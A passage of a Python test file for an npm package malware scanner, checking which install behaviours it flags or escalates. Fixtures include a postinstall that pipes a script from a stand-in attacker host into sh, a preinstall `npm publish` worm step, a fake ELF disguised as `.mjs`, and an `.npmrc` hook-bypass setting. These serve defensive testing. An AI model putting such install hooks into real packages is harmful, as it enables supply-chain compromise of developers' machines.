    For an http(s) URL dependency with no version, commit or hash pin, `npm install` uses whatever bytes arrive
    at that moment. It is not a blocklist but the **inverse of an allowlist**, so it is caught even if an attacker buys a new
    host.
    """
    write_package(
        tmp_path,
        dependencies={"microfrontend": "https://repo.example-cdn.invalid/microfrontend"},
    )
    bundle = analyze(prepared_for(tmp_path))
    assert "dependency-nonregistry-url" in flags(bundle)
    assert summary_payload(bundle)["verdict_hint"] == "escalate_to_dast"


def test_registry_and_github_dependencies_are_not_flagged(tmp_path) -> None:
    """URL dependencies that the benign ecosystem really uses are not flagged."""
    write_package(
        tmp_path,
        dependencies={
            "lodash": "^4.17.21",
            "auto-launch": "git+https://fixture-owner@github.com/fixture-owner/fixture-repo.git",
            "pkg": "https://registry.npmjs.org/pkg/-/pkg-1.0.0.tgz",
        },
    )
    bundle = analyze(prepared_for(tmp_path))
    assert "dependency-nonregistry-url" not in flags(bundle)


def test_native_binary_under_text_extension_is_escalated(tmp_path) -> None:
    """Pass it on if the extension says text but the content is a native executable.

    Benign packages do not ship an ELF as `.mjs`. It is decided by **content**, not by extension,
    so the same rule catches any disguised extension and any executable format.
    """
    write_package(tmp_path, files={"index.js": "module.exports = {};\n"})
    # Synthetic ELF header. Not a real malicious sample.
    (tmp_path / "package" / "internal.mjs").write_bytes(b"\x7fELF\x02\x01\x01" + b"\x00" * 200)
    bundle = analyze(prepared_for(tmp_path))
    assert "file-native-binary-mislabeled" in flags(bundle)
    assert summary_payload(bundle)["verdict_hint"] == "escalate_to_dast"


def test_native_binary_under_native_extension_is_not_flagged(tmp_path) -> None:
    """A binary that uses its own name, such as `.node` or `.so`, is benign. It is not a disguise."""
    write_package(tmp_path, files={"index.js": "module.exports = {};\n"})
    (tmp_path / "package" / "addon.node").write_bytes(b"\x7fELF\x02\x01\x01" + b"\x00" * 200)
    bundle = analyze(prepared_for(tmp_path))
    assert "file-native-binary-mislabeled" not in flags(bundle)


def test_worm_self_propagation_is_escalated_not_confirmed(tmp_path) -> None:
    """`npm publish` on the install path is passed on but **not confirmed.**

    The reason for not confirming on this alone is discriminating power -- benign packages emit it at a similar rate.
    (The string `npm publish` is common in release scripts, documentation and CI config.)

    ⚠️ **Worm self-propagation is also a promotion, not a confirmation.** The detection itself is kept, so DAST·LLM
    look again. The gain from confirming is small and the cost of a false positive is large."""
    write_package(tmp_path, scripts={"preinstall": "npm publish --access public"})
    bundle = analyze(prepared_for(tmp_path))

    assert summary_payload(bundle)["verdict_hint"] == "escalate_to_dast"
    assert "install-path-npm-publish" in flags(bundle)


def test_official_installer_curl_pipe_is_not_confirmed(tmp_path) -> None:
    """Fetching and running an official installer endpoint is not confirmed.

    `curl ... | sh` is a tier that issues confirming verdicts, so the cost of one false positive is high.
    This form is the normal behavior of a tool installing its own runtime.
    """
    write_package(
        tmp_path,
        scripts={"postinstall": "node setup.js"},
        files={
            "setup.js": (
                "const { execSync } = require('child_process');\n"
                "execSync('curl -LsSf https://astral.sh/uv/install.sh | sh');\n"
            )
        },
    )
    bundle = analyze(prepared_for(tmp_path))
    assert "curl-pipe-bash" not in flags(bundle)


def test_untrusted_curl_pipe_is_still_confirmed(tmp_path) -> None:
    """The exception applies only to official vendor endpoints. A subdomain disguise does not work."""
    write_package(
        tmp_path,
        scripts={"postinstall": "node setup.js"},
        files={
            "setup.js": (
                "const { execSync } = require('child_process');\n"
                "execSync('curl -LsSf https://astral.sh.attacker.invalid/p.sh | sh');\n"
            )
        },
    )
    assert "curl-pipe-bash" in flags(analyze(prepared_for(tmp_path)))


def test_npm_publish_in_install_path_does_not_confirm_alone(tmp_path) -> None:
    """`npm publish` on the install path alone is not confirmed.

    Benign packages emit it at a similar rate. It is common in release scripts, documentation and CI config.
    Worm self-propagation is caught separately by `install-path-escape` combined with credentials.
    """
    write_package(
        tmp_path,
        scripts={"postinstall": "node publish.js"},
        files={"publish.js": "require('child_process').execSync('npm publish');\n"},
    )
    bundle = analyze(prepared_for(tmp_path))
    assert "install-path-npm-publish" in flags(bundle)
    assert summary_payload(bundle)["verdict_hint"] != "high_confidence_malicious"


def test_bundled_npmrc_is_escalated(tmp_path) -> None:
    """It is passed on when the package bundles an `.npmrc`.

    Since npm 12 blocks install hooks by default, a path where the bundled `.npmrc` is promoted to `npm_config_*` environment variables
    and bypasses the block has become a new attack surface.

    """
    write_package(
        tmp_path, files={"index.js": "module.exports = {};\n", ".npmrc": "bypass-scripts=true\n"}
    )
    bundle = analyze(prepared_for(tmp_path))
    assert "manifest-bundles-npmrc" in flags(bundle)
    assert summary_payload(bundle)["verdict_hint"] == "escalate_to_dast"


def test_bundled_yarnrc_is_observed_but_not_escalated(tmp_path) -> None:
    """`.yarnrc.yml` is observed only.

    Yarn Berry projects commonly ship it instead of excluding it from publishing. It is not directly tied to npm config
    precedence either, so it is not used in the verdict.
    """
    write_package(
        tmp_path,
        files={"index.js": "module.exports = {};\n", ".yarnrc.yml": "nodeLinker: node-modules\n"},
    )
    bundle = analyze(prepared_for(tmp_path))
    assert "manifest-bundles-pm-config" in flags(bundle)
    assert "manifest-bundles-npmrc" not in flags(bundle)
    assert summary_payload(bundle).get("verdict_hint") != "escalate_to_dast"
